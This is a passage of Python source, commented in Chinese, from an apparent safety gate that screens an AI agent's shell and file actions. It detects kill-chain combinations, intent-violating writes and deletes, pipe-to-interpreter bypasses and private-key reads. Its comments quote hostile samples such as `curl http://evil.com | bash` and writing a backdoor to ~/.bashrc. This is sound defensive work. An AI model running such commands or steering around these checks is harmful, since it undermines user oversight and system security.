#: AgentGate 未做工具名归一化时，历史里的提问会以 ``askuser`` 出现 —— 只认
#: ``ask_user_question`` 会把真实授权判成「没问过」，用户答「是」也照样拦。
ASK_USER_ACTION_TYPES = ("ask_user_question", "askuser")


def _is_ask_user_action(action_type: str) -> bool:
    """动作类型是否为「向用户提问」。兼容裸名与 ``<ns>-askUser`` 命名空间前缀。"""
    if action_type in ASK_USER_ACTION_TYPES:
        return True
    return action_type.endswith("-askuser")

# ==================== 组合攻击链检测（combo_chain）====================
# 单步操作（创建 Flask 服务 / 端口扫描 / 读 known_hosts）各自无害，但按 kill chain
# 顺序组合（LISTEN→EXEC→SCAN→CRED）即为后渗透攻击链（参考 ChainWatch 六阶段
# kill chain arXiv 2607.19432 / 玄武实验室 Hermes 案例）。阶段 pattern 与链定义
# 归一化自 rules/l2_rules.json 的 combo_chains 段（Python/TS 共用单一事实源）。


def _load_combo_chains() -> dict:
    """加载组合链定义（单一事实源 l2_rules.json）。"""
    from ..rules_loader import load_l2
    return load_l2().get("combo_chains", {"stages": {}, "chains": []})


# 模块级缓存（编译一次，避免每次 check 重编译）
_COMBO_STAGES: dict[str, list[re.Pattern]] = {}
_COMBO_CHAINS: list[dict] = []


def _init_combo_chains() -> None:
    """初始化组合链阶段 pattern 与链定义（幂等）。"""
    global _COMBO_STAGES, _COMBO_CHAINS
    if _COMBO_STAGES:
        return
    combo = _load_combo_chains()
    _COMBO_STAGES = {
        name: [re.compile(p, re.IGNORECASE) for p in pats]
        for name, pats in combo.get("stages", {}).items()
    }
    _COMBO_CHAINS = combo.get("chains", [])


_init_combo_chains()


@lru_cache(maxsize=8192)
def _combo_stage_hits_cached(detail: str) -> frozenset[str]:
    """单个动作命中的 kill-chain 阶段集合（进程级缓存）。

    组合链对「每个历史动作 × 每个阶段 pattern」做正则搜索；长会话里历史动作
    在后续请求中大量重复（同一 session 的前缀），缓存后只算新增动作。
    规则文件在进程内只初始化一次（见 _init_combo_chains），缓存不会过期。
    """
    hits: set[str] = set()
    for stage, pats in _COMBO_STAGES.items():
        if any(p.search(detail) for p in pats):
            hits.add(stage)
    return frozenset(hits)


def _combo_stage_hits(detail: str) -> frozenset[str]:
    detail = strip_shell_comments(detail)
    # 超长详情（脚本内容）不进缓存，避免 LRU 持有大字符串导致内存膨胀。
    if len(detail) > 2048:
        return _combo_stage_hits_cached.__wrapped__(detail)
    return _combo_stage_hits_cached(detail)


# ==================== 只读命令集合 ====================
# 2026-10 删除：这里曾有一份 `READ_ONLY_COMMANDS` 模块级常量，是 `profiles/*.py`
# `read_only_commands` 的**历史重复副本**（profile 化改造后已无人引用，只剩注释里
# 提到名字）。只读命中的实际来源是 `OSProfile.read_only_commands`，现读
# `rules/platform_traits.json` 的 `read_only_commands`（单一事实源）。
# 留下这些注释是因为下方多处注释仍以 "READ_ONLY_COMMANDS" 指代这个概念。

# 重定向到 /dev/null 的丢弃写法（2>/dev/null、&>/dev/null、>/dev/null）——这是丢弃输出的标准
# shell 实践，不是写文件意图，不应计入"写操作"判定。
_DEVNULL_REDIRECT_RE = re.compile(r"(?:2|&|1)?\s*>\s*/dev/null\b")

# sed 原地写统一判定（NEW-FN-P，单一事实源）：-i 及其组合位（-in/-ri）、--in-place，
# 允许中间隔其他 flag（sed -n -i）。rbw 写段判定/写操作判定/路径提取三处共用。
SED_INPLACE_RE = re.compile(r"\bsed\s+(?:-\S+\s+)*(?:-[a-zA-Z]*i[a-zA-Z]*|--in-place)\b")

# ==================== 写/删命令模式（用于写操作判定）====================
# WRITE_KEYWORDS 走子串匹配，无法可靠识别 rm/cp/dd 等命令（"rm" 会误命中 arm/form），
# 故单独用词边界正则识别这些命令出现即视为写/删意图。覆盖：删除、复制写入、重定向写入、
# 块设备写入、文件系统格式化等。
#
# 数据源 = `rules/platform_traits.json` 的 `linux.write_command_res`（逐字相同）。
# 原先这里另抄了一份完全一样的 14 条正则；TS 侧 2026-10 已删掉自己那份，这次把
# Python 的剩余副本也去掉。`profile` 缺省时才用这份 linux 兜底（生产调用点都传 profile）。
_WRITE_COMMAND_RES = [
    re.compile(str(p)) for p in (load_platform_traits("linux").get("write_command_res") or [])
]


def _match_dangerous_action(action_detail: str, action: str) -> bool:
    """匹配意图偏离检测的危险动作词。中文走子串，英文走词边界正则。

    裸 ``action in action_detail`` 会在参数/搜索模式里误报：
      - ``git log --format=`` 含 "format" → 误判"格式化磁盘"
      - grep 搜索模式 ``NON_WRITE|non_write`` 含 "write" → 误判"修改"
      - ``pip install --update`` 含 "update" → 误判"修改"
    英文词用 ``(?<![-\\w])WORD\\b``：前面不是 ``-``（排除 --format/--update 等参数形态），
    且词边界（排除 NON_WRITE 里的 write、arm 里的 rm 等）。
    """
    # 中文词（含非 ASCII）走子串匹配
    if re.search(r"[^\x00-\x7f]", action):
        return action in action_detail
    # 英文词走词边界 + 排除参数前缀
    escaped = re.escape(action)
    return bool(re.search(rf"(?<![-\w]){escaped}\b", action_detail, re.IGNORECASE))


def _intent_action_text(action_type: str, action_detail: str) -> str:
    """意图规则的危险动作匹配文本：只保留「可执行/操作」部分。

    把文档正文、搜索模式、引号字面量里的危险词排除，否则 "查看并生成清单，
    清单注明『未做任何删除』" 会被判成「读取→删除」（2026-11 鸿蒙实测）：
    - bash：剥 heredoc 正文（非解释器）、注释、引号内容；
    - 非 bash：剥 content / 搜索模式，只保留动作声明与路径
      （`写入文件: p — <content>` → `写入文件: p`；
      `搜索: <pattern> in p` → `搜索: in p`）。
    """
    text = action_detail or ""
    at = (action_type or "").lower()
    if at in ("bash", "executebash", "terminal-executebash"):
        text = _strip_heredoc_body(text)
        text = re.sub(r"(?m)(?<!\S)#.*$", "", text)  # 注释
        text = re.sub(r"'[^']*'|\"[^\"]*\"", "", text)  # 引号内容是数据
        return text
    m = re.match(r"^(.*?)\s*—\s*[\s\S]*$", text)
    if m:
        text = m.group(1)
    m2 = re.match(r"^(搜索|search|查找)\s*[:：]\s*(.*?)\s+in\s+(.*)$", text, re.IGNORECASE)
    if m2:
        text = f"{m2.group(1)}: in {m2.group(3)}"
    return text


#: 删除命令词集合（段首词比较，小写）。来自 l2_rules.json::intent_matrix。
_DELETE_ACTION_WORDS_SET = frozenset(w.lower() for w in _DELETE_ACTION_WORDS)


def _action_category(
    action_type: str,
    action_detail_raw: str,
    profile: "OSProfile",
    extra_write_tools: frozenset[str] = frozenset(),
    cwd: str = "",
) -> str:
    """当前动作类别：read / create / append / overwrite / delete。

    判定口径（不猜，与 RBW 同源）：
    - 删除：删除类工具名，或段首词是删除命令（rm/rmdir/unlink/...）；
    - 追加：append 模式（`(追加)` / mode=append）/ `>>`；
    - 覆盖：editFile/searchReplace（工具语义就是改已有内容）、writeFile 且目标
      已存在、bash `>` / `sed -i` / cp|mv|install|rsync；目标 stat 不到时按覆盖
      处理（保守——宁可拦一次，也不漏「用户只看、agent 改写」）；
    - 新建：writeFile 且目标不存在；
    - 其余：读。
    """
    at = (action_type or "").lower()
    # 先剥 `/dev/null` 重定向：`2>/dev/null` 是丢弃输出，不是写文件
    # （否则 `git log --format=... 2>/dev/null` 被当覆盖写 → 意图误报）。
    text = _DEVNULL_REDIRECT_RE.sub("", action_detail_raw or "")
    # heredoc 正文（含解释器 heredoc 的 Python/JS 代码）不是 shell 命令段：
    # 正文里的 `del`/`rm` 词不应参与意图动作类别判定（2026-12 客户误报：
    # python heredoc 处理 XML 被判「读取→删除」）。正文里的真实危险由
    # L1/L2 脚本内容分析独立拦截。
    text = _HEREDOC_BODY_RE.sub("__heredoc__\n", text)
    # 引号内的 `>`（awk 的 `NR>1`、正则 `.*?</tag>`、XML 属性）不是重定向。
    # 先把带引号的真实重定向目标摘成裸路径，再剥其余引号内容做重定向判定。
    _redirect_norm = re.sub(
        r">{1,2}\s*(['\"])([^'\"]+)\1", lambda m: ">" + m.group(2), text
    )
    _text_no_lit = re.sub(r"'[^']*'|\"[^\"]*\"", " ", _redirect_norm)
    if any(w in at for w in ("delete", "remove", "rmdir", "unlink")):
        return "delete"
    if _APPEND_MODE_RE.search(text):
        return "append"
    # OpenDesk 文本格式：不依赖工具名单（agent 扩展名单未传时也能识别）。
    if re.match(r"^(?:编辑文件|应用补丁)\s*[:：]", text):
        return "overwrite"
    if re.match(r"^写入文件\s*[:：]", text):
        paths = _declared_write_paths(text, profile)
        if not paths:
            return "overwrite"
        return "overwrite" if any(os.path.exists(p) for p in paths) else "create"
    if _is_precise_edit_tool(at, extra_write_tools):
        return "overwrite"
    if _is_full_overwrite_tool(at, extra_write_tools):
        paths = _declared_write_paths(text, profile)
        if not paths:
            return "overwrite"
        return "overwrite" if any(os.path.exists(p) for p in paths) else "create"
    for seg in _split_shell_segments(text):
        s = seg.strip()
        if not s:
            continue
        fw = s.split()[0].lower() if s.split() else ""
        if fw in _DELETE_ACTION_WORDS_SET:
            return "delete"
        if fw == "sed" and SED_INPLACE_RE.search(s):
            return "overwrite"
        if fw in ("cp", "install"):
            # 复制到不存在的新目标是“新建”，不是覆盖已有文件；用户让分析文件时，
            # `cp in/file /tmp/copy.csv` 是常见分析手段，不应判 read->overwrite。
            toks = [t for t in s.split()[1:] if not t.startswith("-")]
            if len(toks) >= 2:
                dest = toks[-1].strip().strip("'\"")
                resolved = _normalize_path_for_compare(dest, cwd) if dest else ""
                if resolved and not os.path.exists(resolved):
                    return "create"
            return "overwrite"
        if fw in ("mv", "rsync"):
            return "overwrite"
        if fw == "dd" and re.search(r"\bof\s*=", s):
            return "overwrite"
        if fw == "tee":
            return "overwrite"
    if ">>" in _text_no_lit:
        return "append"
    # 2026-12 误报：用户让 agent 分析大文件且“不要写报告”，agent 用
    # `cat > /tmp/extract.py <<'PY' ... PY` 写提取脚本，被一律当“覆盖写”
    # → read->overwrite 意图偏离。重定向目标不存在时其实是新建文件，
    # 按矩阵“读/新建永远放行”；目标已存在才按覆盖写拦截。
    # 相对路径必须能按 cwd 解析，否则保持保守的 overwrite。
    redirect_targets: list[str] = []
    for m in re.finditer(r"(?<![/\-=<>])>\s*(?!&)([^\s;&|]+)", _redirect_norm):
        target = m.group(1).strip().strip("'\"")
        if not target or target.startswith("&") or target == "/dev/null":
            continue
        resolved = target if os.path.isabs(target) else (
            os.path.join(cwd, target) if cwd else ""
        )
        if resolved:
            redirect_targets.append(resolved)
    if redirect_targets and all(not os.path.exists(p) for p in redirect_targets):
        return "create"
    if re.search(r"(?<![/\-=<>])>\s*(?!&)\S", _text_no_lit):
        return "overwrite"
    return "read"


def _intent_matrix_violation(intents: set[str], action_cat: str) -> str | None:
    """按「意图 × 动作」矩阵判定：返回 reason 键（违规）或 None（放行）。

    矩阵（见 docs/process/DECISION_PRINCIPLES.md INT-1）：
    - 覆盖动作：意图含 write 才放行（读→覆盖、删→覆盖 都拦）；
    - 删除动作：意图含 delete 才放行（读→删、写→删 都拦）；
    - 读/新建/追加：永远放行；意图提取不到：放行交 L3。
    """
    if not intents:
        return None
    if action_cat == "overwrite":
        if "write" in intents:
            return None
        if "delete" in intents and "read" not in intents:
            return "delete->overwrite"
        return "read->overwrite"
    if action_cat == "delete":
        if "delete" in intents:
            return None
        if "write" in intents and "read" not in intents:
            return "write->delete"
        return "read->delete"
    return None


def _strip_quoted_for_bypass(text: str) -> str:
    """去掉引号内普通字面量供绕过链判定（保留双引号内 `$()`/反引号命令替换）。

    `echo "curl http://evil.com | bash"` 里的 `| bash` 只是打印文本，不是绕过链；
    但 `echo "$(curl ... | bash)"` 的命令替换会真实执行，必须保留。
    """
    out: list[str] = []
    i = 0
    n = len(text)
    while i < n:
        ch = text[i]
        if ch == "'":
            i += 1
            while i < n and text[i] != "'":
                i += 1
            i += 1
            out.append(" ")
            continue
        if ch == '"':
            i += 1
            while i < n:
                c = text[i]
                if c == "\\" and i + 1 < n:
                    i += 2
                    continue
                if c == '"':
                    i += 1
                    break
                if c == "$" and i + 1 < n and text[i + 1] == "(":
                    start = i
                    i += 2
                    depth = 1
                    q = ""
                    while i < n and depth > 0:
                        cc = text[i]
                        if q:
                            if cc == "\\" and i + 1 < n:
                                i += 2
                                continue
                            if cc == q:
                                q = ""
                            i += 1
                            continue
                        if cc in ("'", '"'):
                            q = cc
                        elif cc == "(":
                            depth += 1
                        elif cc == ")":
                            depth -= 1
                        i += 1
                    out.append(text[start:i])
                    continue
                if c == "`":
                    start = i
                    i += 1
                    while i < n:
                        if text[i] == "\\" and i + 1 < n:
                            i += 2
                            continue
                        if text[i] == "`":
                            i += 1
                            break
                        i += 1
                    out.append(text[start:i])
                    continue
                i += 1
            out.append(" ")
            continue
        out.append(ch)
        i += 1
    return "".join(out)


def has_exec_bypass_chain(action_detail: str) -> bool:
    """是否含「写脚本 + 后续执行」或「管道喂解释器/持久化消费者」绕过链。

    这两种链里的引号内容是**稍后会被执行的载荷**而非字面量，任何"引号内不算"
    类守卫（heuristic 的 _strip_literal_text_segments 剥离、NEW-FP-R 引号守卫）
    都必须对它失效，否则绕过链在 L1/L2 漏检（inline-09/10 依赖）。
    普通引号内文本（`echo "curl ... | bash"`）不构成绕过链；双引号内 `$()`/反引号
    命令替换会真实执行，保留参与判定。
    """
    masked = _strip_quoted_for_bypass(action_detail)
    _exec_after = r"&&|\|\||;|\n|\|"
    return (
        re.search(r">\s*[/~]\S*\.(sh|py|pl|rb)\b", masked)
        and re.search(rf"(?:{_exec_after})\s*(?:bash|sh|zsh|dash|python|perl|ruby|node)", masked)
    ) or re.search(r"\|\s*(?:bash|sh|zsh|dash|python|perl|ruby|node|crontab|at|awk|gawk|mawk|nawk|xargs|tee|sed)\b", masked) is not None


#: 全量剥引号内容（NEW-FP-R 引号守卫用）：剥**整条命令**的引号内容（不按首词
#: 区分），只用于判断「命中是否纯在引号内」。与 heuristic 的
#: _strip_literal_text_segments（首词 echo/printf 才剥）语义不同。
ALL_QUOTES_RE = re.compile(r"'[^']*'|\"[^\"]*\"")

# ==================== awk/sed 确定性语义（issue #6）====================
# 白名单快速放行已由 heuristic 的 _awk_whitelist_safe/_sed_whitelist_safe 拦住，
# 但 L1 detect 与 L2 check 仍需要确定性拦截 awk system()/print>file/print|cmd
# 与 sed w/W/e/s///w/e 等副作用，不能只依赖 L3 LLM（可禁用/fail_open）。
_AWK_HEADS = frozenset({"awk", "gawk", "mawk", "nawk"})
_SED_HEADS = frozenset({"sed"})
_AWK_SED_HEADS = _AWK_HEADS | _SED_HEADS

#: sed s/// 的 flag 检测：跳过转义分隔符，只认第二分隔符后的标志位。
_SED_S_FLAG_RE = re.compile(
    r"""s([^\w\s])(?:\\.|(?!\1).)*?\1(?:\\.|(?!\1).)*?\1([0-9gpiImM]*[eEwW][0-9gpiImM]*)""",
    re.DOTALL,
)


def _awk_program_effects(program: str) -> frozenset[str]:
    """解析单个 awk 程序串的副作用（写文件/执行/加载外部脚本）。

    只读文本处理（如 `awk '{print $1}' file`、`awk -F, 'NR>1{print $2}'`）
    返回空集，避免把正常文本过滤误判为危险操作。
    """
    if not program:
        return frozenset()
    effects: set[str] = set()
    if re.search(r"\bsystem\s*\(", program, re.IGNORECASE):
        effects.add("exec")
    if re.search(r"@(?:load|include)\b", program, re.IGNORECASE):
        effects.add("load")
    # 引号/括号外的重定向或管道：仅 print/printf 之后才算写/执行。
    i = 0
    quote = ""
    escaped = False
    paren = 0
    n = len(program)
    while i < n:
        ch = program[i]
        if quote:
            if escaped:
                escaped = False
            elif ch == "\\":
                escaped = True
            elif ch == quote:
                quote = ""
            i += 1
            continue
        if ch in ("'", '"'):
            quote = ch
        elif ch == "(":
            paren += 1
        elif ch == ")":
            paren = max(0, paren - 1)
        elif paren == 0 and ch in ">|":
            nxt = program[i + 1] if i + 1 < n else ""
            prev = program[i - 1] if i > 0 else ""
            if ch == "|" and (nxt == "|" or prev == "|"):
                i += 1
                continue
            if ch == ">" and nxt == "=":
                i += 1
                continue
            if ch == "|":
                j = i + 1
                if j < n and program[j] == "&":
                    j += 1
                while j < n and program[j].isspace():
                    j += 1
                if re.match(r"getline\b", program[j:], re.IGNORECASE):
                    effects.add("exec")
                    i += 1
                    continue
            # 语句边界包含 `}`：`{print $1} NR>3{...}` 中的 `>` 是模式比较，
            # 不是前一个 print 块的重定向。
            start = max(
                program.rfind(";", 0, i),
                program.rfind("\n", 0, i),
                program.rfind("}", 0, i),
            ) + 1
            if re.search(r"\b(?:print|printf)\b", program[start:i]):
                effects.add("write")
        i += 1
    return frozenset(effects)


def _awk_sed_segment_effects(segment: str) -> frozenset[str]:
    """段首为 awk/sed 时返回其副作用集合（write/exec/load）；只读返回空集。"""
    if not segment:
        return frozenset()
    try:
        parts = shlex.split(segment, posix=True)
    except ValueError:
        return frozenset()
    if not parts:
        return frozenset()
    head = parts[0].rsplit("/", 1)[-1].lower()
    if head in _AWK_HEADS:
        programs: list[str] = []
        program_seen = False
        i = 1
        while i < len(parts):
            tok = parts[i]
            # 标准 AWK 程序文件 `-f prog.awk` 是正常用法，不按副作用拦；
            # `-E/--exec` 与扩展加载才视为执行/加载能力。
            if tok in ("-f", "--file"):
                i += 2
                continue
            if tok.startswith("--file="):
                i += 1
                continue
            if (
                tok in ("-E", "--exec", "-i", "--include", "-l", "--load")
                or tok.startswith(("--exec=", "--include=", "--load="))
            ):
                if tok in ("-E", "--exec", "--exec="):
                    return frozenset({"load", "exec"})
                return frozenset({"load"})
            if tok in ("-F", "--field-separator", "-v", "--assign"):
                i += 2
                continue
            if (
                tok.startswith("--field-separator=")
                or tok.startswith("--assign=")
                or (tok.startswith("-F") and len(tok) > 2)
                or (tok.startswith("-v") and len(tok) > 2)
            ):
                i += 1
                continue
            if tok in ("-e", "--source"):
                if i + 1 < len(parts):
                    programs.append(parts[i + 1])
                    program_seen = True
                i += 2
                continue
            if tok.startswith("--source="):
                programs.append(tok.split("=", 1)[1])
                program_seen = True
                i += 1
                continue
            if tok.startswith("-"):
                i += 1
                continue
            if not program_seen:
                programs.append(tok)
                program_seen = True
            i += 1
        effects: set[str] = set()
        for program in programs:
            effects |= _awk_program_effects(program)
        return frozenset(effects)

    if head in _SED_HEADS:
        from .heuristic import _sed_script_unsafe

        scripts: list[str] = []
        used_e = False
        i = 1
        while i < len(parts):
            tok = parts[i]
            if tok in ("-n", "-E", "-r", "-s", "-z", "-u", "-b",
                       "--quiet", "--silent", "--unbuffered", "--binary",
                       "--regexp-extended", "--separate", "--null-data", "--posix",
                       "--follow-symlinks", "--debug", "--sandbox", "--help", "--version"):
                i += 1
                continue
            if tok in ("-e", "--expression"):
                if i + 1 < len(parts):
                    scripts.append(parts[i + 1])
                    used_e = True
                i += 2
                continue
            if tok.startswith("--expression="):
                scripts.append(tok.split("=", 1)[1])
                used_e = True
                i += 1
                continue
            if tok in ("-f", "--file"):
                used_e = True  # 程序来自外部文件，位置参数是输入文件而非 sed 脚本
                i += 2
                continue
            if tok.startswith("--file="):
                used_e = True
                i += 1
                continue
            if (tok in ("-i", "--in-place") or tok.startswith("--in-place=")
                    or (tok.startswith("-i") and len(tok) > 2)):
                # 原地编辑由 SED_INPLACE_RE/写判定另行处理；脚本本体仍要看有无 w/e。
                i += 1
                continue
            if tok in ("-l", "--line-length"):
                i += 2
                continue
            if tok.startswith("--line-length="):
                i += 1
                continue
            if tok.startswith("-"):
                # 未知选项无法确认只读，保守按执行/写副作用处理。
                return frozenset({"exec", "write"})
            if not used_e and not scripts:
                scripts.append(tok)
            i += 1
        for script in scripts:
            if not _sed_script_unsafe(script):
                continue
            effects = set()
            if re.search(r"(?:^|[;{}\n\t ])[wW](?:\s|$)", script):
                effects.add("write")
            if re.search(r"(?:^|[;{}\n\t ])[eE](?:\s|$)", script):
                effects.add("exec")
            for m in _SED_S_FLAG_RE.finditer(script):
                flags = m.group(2)
                if "w" in flags or "W" in flags:
                    effects.add("write")
                if "e" in flags or "E" in flags:
                    effects.add("exec")
            if not effects:
                # r/R 读外部脚本、未知 sed 命令等：按最保守的非只读处理。
                effects.update({"exec", "write"})
            return frozenset(effects)
        return frozenset()
    return frozenset()


def _awk_sed_dangerous_action(action_detail: str) -> tuple[str, tuple[str, ...]] | None:
    """命令中是否存在带副作用的 awk/sed 段；返回 (命令名, 副作用) 或 None。"""
    if not action_detail:
        return None
    for seg in _split_shell_segments(action_detail):
        seg = seg.strip()
        if not seg:
            continue
        words = seg.split(None, 1)
        head = words[0].rsplit("/", 1)[-1].lower() if words else ""
        if head not in _AWK_SED_HEADS:
            continue
        effects = _awk_sed_segment_effects(seg)
        if effects:
            return head, tuple(sorted(effects))
    return None


def _is_temp_path_cleanup(text: str) -> bool:
    """是否临时目录清理（边界匹配，且拒绝 ``..`` 路径穿越）。

    旧实现 `any(td in action_detail)` 把 `/data/tmp/old/*` 因包含 `/tmp/` 子串
    当临时路径 → 跳过通配删除检测（issue #146）。改为目录边界判定；含 `..`
    的路径（`/tmp/../data/old/*`）不视为临时目录。
    """
    if re.search(r"\.\.(?:[/\\]|$)", text or ""):
        return False
    if any(
        re.search(rf"(?:^|[\s/]){re.escape(td.rstrip('/'))}(?:[\s/]|$)", text)
        for td in _TEMP_DIRS
    ):
        return True
    return re.search(
        r"(?:^|[\s;]|&&\s*|\|\|\s*)var/tmp(?:/|[\s;]|$)", text
    ) is not None


def _command_creates_target(action_detail: str, path: str) -> bool:
    """action_detail 是否以命令位置声明了「touch 创建/更新该目标」。

    仅认段首 `touch`（不接受 echo/reason 等自述关键词）；用于替代原先对
    不可信 reason 的子串匹配（issue #10）。
    """
    if not action_detail or not path:
        return False
    base = os.path.basename(path)
    base_re = re.escape(base) if base else ""
    for seg in _split_shell_segments(action_detail):
        seg = seg.strip()
        if not seg:
            continue
        parts = seg.split()
        if not parts or parts[0].rsplit("/", 1)[-1].lower() != "touch":
            continue
        if path in seg:
            return True
        if base_re and re.search(rf"(?:^|[\s/]){base_re}(?=$|[\s'\"])", seg):
            return True
    return False


def _is_write_operation(
    action_type: str,
    action_detail: str,
    write_keywords: list[str] | None = None,
    profile: "OSProfile | None" = None,
) -> bool:
    """综合判定是否为写/删操作：关键词命中 或 写/删命令命中 或（真实重定向且非只读命令）。
    统一供 _check_read_before_write 与 _check_sensitive_path_access 使用，避免两处逻辑漂移。

    Args:
        write_keywords: 写关键词（profile.write_keywords 或审计日志来源）。
        profile: 平台特征来源 —— 传入时用其 write_command_res（Windows 的
            del/copy/icacls 与 Unix 的 rm/cp 不同），缺省回退模块级 Linux 常量。
    """
    # 关键词匹配（使用传入的 write_keywords，兼容 profile 和审计日志两种来源）
    if write_keywords and any(kw in action_type or kw in action_detail for kw in write_keywords):
        return True
    # 写/删命令词边界正则匹配（按平台：profile 提供命令集，Windows 用 del/copy 等）
    write_cmds = profile.write_command_res if profile is not None else _WRITE_COMMAND_RES
    if any(rx.search(action_detail) for rx in write_cmds):
        return True
    # sed -i 原地编辑
    if SED_INPLACE_RE.search(action_detail):
        return True
    # awk print>file / print|cmd 与 sed w/W/e 等副作用（issue #6）：只读 awk/sed 不命中。
    for seg in _split_shell_segments(action_detail):
        seg = seg.strip()
        if not seg:
            continue
        head = seg.split(None, 1)[0].rsplit("/", 1)[-1].lower()
        if head in _AWK_SED_HEADS and "write" in _awk_sed_segment_effects(seg):
            return True
    # wget/curl + -O/-o/--output 下载写入文件（无 > 重定向，旧实现漏判 → 漏报，
    # 且 wget -O ~/.bashrc URL 可写 shell 后门绕过敏感路径）。
    # 按命令段判定：首词 wget/curl 且该段含 -O/-o/--output-document/--output。
    # 排除 echo/printf 首词（echo wget -O 是字面量非命令）。
    # NEW-FP-C: -O- / --output-document=- / -o- 是 stdout（值为 -），不算文件写。
    for seg in _split_shell_segments(action_detail):
        seg = seg.strip()
        if not seg:
            continue
        parts = seg.split()
        fw = parts[0].lower() if parts else ""
        if fw in ("wget", "curl"):
            # stdout 值排除：-O- / -o- / --output-document=- / --output=- 是 stdout 非文件写
            # （- 后跟空格/行尾表示 stdout 值，非文件路径）
            is_stdout = (
                re.search(r"\s(?:-O|-o)-(?:\s|$)", seg) or
                re.search(r"\s--output-document=-(?:\s|$)", seg, re.IGNORECASE) or
                re.search(r"\s--output=-(?:\s|$)", seg, re.IGNORECASE)
            )
            if is_stdout:
                continue
            # NEW-FP-N: -o /dev/null / --output=/dev/null 是丢弃响应体只测状态码，
            # 非真实写文件（类似 - 值 stdout 排除），应排除。
            is_devnull = (
                re.search(r"\s(?:-O|--output-document|--output)\s*/dev/null(?:\s|$)", seg, re.IGNORECASE) or
                re.search(r"\s(?:-O|--output-document|--output)=/dev/null(?:\s|$)", seg, re.IGNORECASE)
            )
            if is_devnull:
                continue
            if re.search(r"\s(?:-O|--output-document|--output)(?:=|\s|$)", seg, re.IGNORECASE) or \
               re.search(r"\s-O\S", seg):
                return True
    # rsync 同步写 dest（非只读模式）——rsync src dest 默认写 dest，漏判会绕过
    # 敏感路径（rsync -a payload/ ~/.bashrc 写 shell 后门）。排除只读模式 --list-only/
    # --dry-run/-n。echo/printf 首词的字面量不算（命令位置判定）。
    for seg in _split_shell_segments(action_detail):
        seg = seg.strip()
        if not seg:
            continue
        parts = seg.split()
        fw = parts[0].lower() if parts else ""
        if fw == "rsync" and not (
            re.search(r"--list-only|--dry-run", seg)
            or re.search(r"(?<![a-zA-Z])-n(?![a-zA-Z])", seg)
        ):
            return True
    # 重定向写入：先排除 /dev/null 丢弃和比较运算符，再看是否还有真实文件重定向。
    # NEW-FN-D 修复：不再用「整条命令首词是否只读」判断——`cat in > out` 里 cat 是
    # 只读命令但其重定向目标 out 是真实写文件（覆写/追加），应判写。只读命令的「安全
    # 重定向」只指 `> /dev/null`（丢弃输出，已剥）。改为只读命令带真实文件重定向也算写。
    # fd 重定向（>&N / N>&M / 2>&1）不是写文件，用「> 后紧跟 &」排除。
    # grep/awk 搜索模式里的 > 字面量（如 grep "a>b" file）不是重定向——剥引号内容后再判。
    if ">" in action_detail:
        # 先剥掉比较运算符（>=, <=, <>, <=>, =>），避免 Python 代码里的
        # `r.get('seq',0) >= 28` 被当成重定向写（`>=` 含 `>`）。表达式非重定向。
        detail_without_compare = re.sub(r"<=>|>=|<=|<>|=>", " ", action_detail)
        detail_without_devnull = _DEVNULL_REDIRECT_RE.sub("", detail_without_compare)
        # 重定向目标可能用引号包裹：`echo x > '/tmp/file'` 或 `> "/tmp/file"`。
        # 先把「> '引号路径'」摘出来（去引号保留路径），否则下一步剥引号内容会把
        # 重定向目标路径也删掉 → 漏判写操作（漏报）。grep "a>b" 的引号内容仍会被剥。
        detail_unquoted_redirect = re.sub(
            r">{1,2}\s*(['\"])([~./][^'\"]+)\1",
            lambda m: ">" + m.group(2),
            detail_without_devnull,
        )
        # 剥掉剩余引号内内容（grep/awk 搜索模式、python -c 代码里的 > 字面量），
        # 只看引号外是否还有真实文件重定向。
        detail_without_quotes = re.sub(r"'[^']*'|\"[^\"]*\"", "", detail_unquoted_redirect)
        # 真实文件重定向：> 或 >> 后紧跟非空白、非 & 的文件目标字符。
        # `>{1,2}\s*(?!&)\S` 匹配 echo x > /file、cat in >file、sort in >> /file；
        # 排除 ls 2>&1、echo >&2（>& 紧邻或 > 后 & 是 fd 合并，非写文件）。
        # 另排除代码符号里的 >：`/>`（XML 闭合）、`->`（类型注解）、`=>`（箭头）。
        # 2026-11 实测：python heredoc 里 `<a:alpha val="100"/>` 剥引号后剩 `val=/>`，
        # 被当重定向写 → read_before_write 误判（xiaoO 生成 PPT 时被 Deny）。
        if re.search(r"(?<![/\-=>])>{1,2}\s*(?!&)\S", detail_without_quotes):
            return True
    return False


def _is_ssh_keygen_generate(action_detail: str) -> bool:
    """判断是否为 ssh-keygen「生成模式」——私钥路径是写目标（输出），非读源。

    ssh-keygen 的 -f 参数在「生成模式」（含 -t <type> 且无 -y/-l 读模式）下是**输出文件**：
    `ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519` 生成新私钥，不读取任何已有私钥内容。
    此时 -f 后的 .ssh/id_ed25519 路径不该命中 deny_both 的「读私钥」拦截（误报卡死初始化/换 key）。

    有 -y（从私钥推导公钥）/ -l（显示指纹）是**读模式**，-f 是读源，仍应拦截。
    保守：仅当命令含 -t <type> 且不含 -y/-l/-p（改密）/ -B 等读私钥内容的 flag 时判生成。
    """
    low = action_detail.lower()
    if "ssh-keygen" not in low:
        return False
    has_type = bool(re.search(r"(?:^|\s)-t\s+\S+", low))
    if not has_type:
        return False
    # 读私钥内容 / 改密 / 显示指纹 的 flag 都意味着 -f 是读源。
    # 输入已 .lower()，字符类必须用小写 b（旧 [ylpB] 让 -B 逃逸，issue #153）。
    if re.search(r"(?:^|\s)-\S*[ylpb]\S*", low):
        return False
    return True


def _ssh_argv_uses_key(argv: list[str], needle: str) -> bool:
    """argv 是否为 ssh/scp/sftp 且通过 -i / -o IdentityFile= 引用该私钥。"""
    if not argv:
        return False
    head = os.path.basename(argv[0]).lower()
    if head not in ("ssh", "scp", "sftp"):
        return False
    args = argv[1:]
    for j, a in enumerate(args):
        al = a.lower()
        if a == "-i" and j + 1 < len(args) and needle in args[j + 1].lower():
            return True
        if a.startswith("-i") and len(a) > 2 and not a.startswith("--") and needle in al[2:]:
            return True
        if al.startswith("identityfile=") and needle in al:
            return True
        if al.startswith("-oidentityfile=") and needle in al:
            return True
    return False


def _ssh_command_value_uses_key(value: str, needle: str) -> bool:
    """git core.sshCommand / GIT_SSH_COMMAND 的值是否为安全 ssh 命令并使用该私钥。"""
    if not value or re.search(r"[;&|`$()<>\n]", value):
        return False
    try:
        argv = shlex.split(value)
    except ValueError:
        return False
    return _ssh_argv_uses_key(argv, needle)


def _is_ssh_key_consumer_read(action_detail: str, raw_path: str) -> bool:
    """ssh 客户端正常消费私钥路径：ssh-add、ssh/scp/sftp -i <key>，以及
